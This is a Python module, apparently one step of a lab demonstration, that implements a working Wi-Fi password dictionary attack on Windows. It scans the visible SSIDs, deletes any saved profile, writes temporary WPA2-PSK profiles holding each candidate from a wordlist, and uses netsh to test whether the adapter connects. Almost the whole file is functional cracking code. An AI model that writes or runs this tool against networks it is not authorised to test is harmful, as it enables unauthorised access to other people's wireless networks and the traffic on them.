"""
Attacker step 1: Wi-Fi password dictionary attack (Windows, netsh).
============================================================================

The attacker knows only the SSID. For each candidate password it builds a
temporary WPA2-PSK profile, asks Windows to connect, and checks whether the
interface actually associated. The first password that connects is the key.

CRITICAL correctness rule (no false positives):
  An attacker must NOT already know the password. If the PC still has the
  network saved, Windows stays auto-connected and EVERY candidate looks correct.
  So before cracking we delete the saved profile and require a genuinely
  DISCONNECTED starting state; a password counts only if it moves the adapter
  from disconnected -> connected (held across two checks). If the PC refuses to
  disconnect (it has the password saved), we stop and tell the user to "Forget"
  the network - that is the honest precondition for a crack.

Robustness: we match the exact visible SSID (iOS curly apostrophe vs straight '),
and detect association in a locale-independent way (the SSID value appears in
`netsh wlan show interfaces` only while connected).
"""

from __future__ import annotations

import os
import re
import subprocess
import tempfile
import threading
import time
from xml.sax.saxutils import escape

_NO_WINDOW = 0x08000000 if os.name == "nt" else 0

_PROFILE = """<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
  <name>{ssid}</name>
  <SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig>
  <connectionType>ESS</connectionType>
  <connectionMode>manual</connectionMode>
  <MSM><security>
    <authEncryption>
      <authentication>WPA2PSK</authentication>
      <encryption>AES</encryption>
      <useOneX>false</useOneX>
    </authEncryption>
    <sharedKey>
      <keyType>passPhrase</keyType>
      <protected>false</protected>
      <keyMaterial>{key}</keyMaterial>
    </sharedKey>
  </security></MSM>
</WLANProfile>
"""


def _netsh(*args) -> str:
    try:
        out = subprocess.run(["netsh", *args], capture_output=True,
                             creationflags=_NO_WINDOW, timeout=25)
        return (out.stdout or b"").decode("mbcs", "ignore")
    except Exception as exc:                                  # noqa: BLE001
        return f"__error__ {exc}"


def _norm(s: str) -> str:
    for ap in ("’", "‘", "ʼ", "`"):
        s = s.replace(ap, "'")
    return " ".join(s.split()).casefold()


def visible_ssids() -> list[str]:
    txt = _netsh("wlan", "show", "networks")
    names = [m.group(1).strip()
             for m in re.finditer(r"^\s*SSID\s+\d+\s*:\s*(.*)$", txt, re.MULTILINE)]
    return [n for n in names if n]


def resolve_ssid(target: str) -> tuple[str, bool, list[str]]:
    vis = visible_ssids()
    for s in vis:
        if _norm(s) == _norm(target):
            return s, True, vis
    return target, False, vis


def is_connected_to(ssid: str) -> bool:
    txt = _netsh("wlan", "show", "interfaces")
    return _norm(ssid) in _norm(txt)


def saved_profiles() -> list[str]:
    txt = _netsh("wlan", "show", "profiles")
    return [m.group(1).strip() for m in re.finditer(r"Profile\s*:\s*(.+)$", txt, re.MULTILINE)]


def has_saved_profile(ssid: str) -> bool:
    return any(_norm(p) == _norm(ssid) for p in saved_profiles())


def forget(ssid: str):
    """Disconnect and delete every saved copy of the profile."""
    _netsh("wlan", "disconnect")
    for _ in range(3):
        _netsh("wlan", "delete", "profile", f"name={ssid}")
        time.sleep(0.5)
        if not has_saved_profile(ssid):
            break


def load_wordlist(path: str) -> list[str]:
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]


def try_password(ssid: str, password: str, timeout: float = 16.0) -> bool:
    """Test ONE password from a disconnected state. Returns True only if this
    candidate actually authenticates (disconnected -> connected, held)."""
    forget(ssid)                                   # remove any saved real password
    if is_connected_to(ssid):                      # must start disconnected
        return False
    xml = _PROFILE.format(ssid=escape(ssid), key=escape(password))
    fd, path = tempfile.mkstemp(suffix=".xml")
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            f.write(xml)
        _netsh("wlan", "add", "profile", f"filename={path}", "user=current")
        _netsh("wlan", "connect", f"name={ssid}", f"ssid={ssid}")
        deadline = time.time() + timeout
        stable = 0
        while time.time() < deadline:
            if is_connected_to(ssid):
                stable += 1
                if stable >= 2:
                    return True
            else:
                stable = 0
            time.sleep(1.5)
        return False
    finally:
        try:
            os.remove(path)
        except OSError:
            pass
        if not is_connected_to(ssid):
            forget(ssid)


def crack(ssid: str, wordlist_path: str, on_attempt=None, on_log=None,
          stop_event: "threading.Event | None" = None, timeout: float = 16.0):
    on_attempt = on_attempt or (lambda pw, ok, i, total: None)
    on_log = on_log or (lambda m: None)

    exact, visible, vis = resolve_ssid(ssid)
    on_log("Visible networks: " + (", ".join(vis) if vis else "(none - is Wi-Fi on?)"))
    if visible:
        on_log(f"Target SSID found; using exact name: {exact!r}")
    else:
        on_log(f"WARNING: '{ssid}' not visible. On iPhone keep the Personal Hotspot "
               f"screen open and turn ON 'Maximize Compatibility' (2.4 GHz). Trying anyway ...")

    # Precondition: the attacker must NOT already know the password.
    on_log("Forgetting any saved copy of the network for an honest crack ...")
    forget(exact)
    if is_connected_to(exact) or has_saved_profile(exact):
        on_log("ABORT: this PC still has the network saved / stays connected, so every "
               "password would look correct. On PC3: Settings -> Network & Internet -> "
               "Wi-Fi -> Manage known networks -> " + repr(exact) + " -> FORGET (and turn "
               "off auto-connect), then run the crack again. An attacker's PC must not "
               "already know the password.")
        return None
    on_log("Clean start confirmed (disconnected, no saved profile). Beginning dictionary attack ...")

    words = load_wordlist(wordlist_path)
    total = len(words)
    for i, pw in enumerate(words, 1):
        if stop_event is not None and stop_event.is_set():
            return None
        ok = try_password(exact, pw, timeout)
        on_attempt(pw, ok, i, total)
        if ok:
            return pw
    return None


def diagnose(ssid: str) -> str:
    exact, visible, vis = resolve_ssid(ssid)
    return "\n".join([
        f"configured SSID : {ssid!r}",
        f"visible?        : {visible}  (exact={exact!r})",
        "visible SSIDs   : " + (", ".join(vis) if vis else "(none)"),
        f"saved profile?  : {has_saved_profile(exact)}   "
        f"(if True, FORGET it before cracking)",
        f"connected now?  : {is_connected_to(exact)}",
        "", "=== netsh wlan show interfaces ===", _netsh("wlan", "show", "interfaces").strip(),
    ])
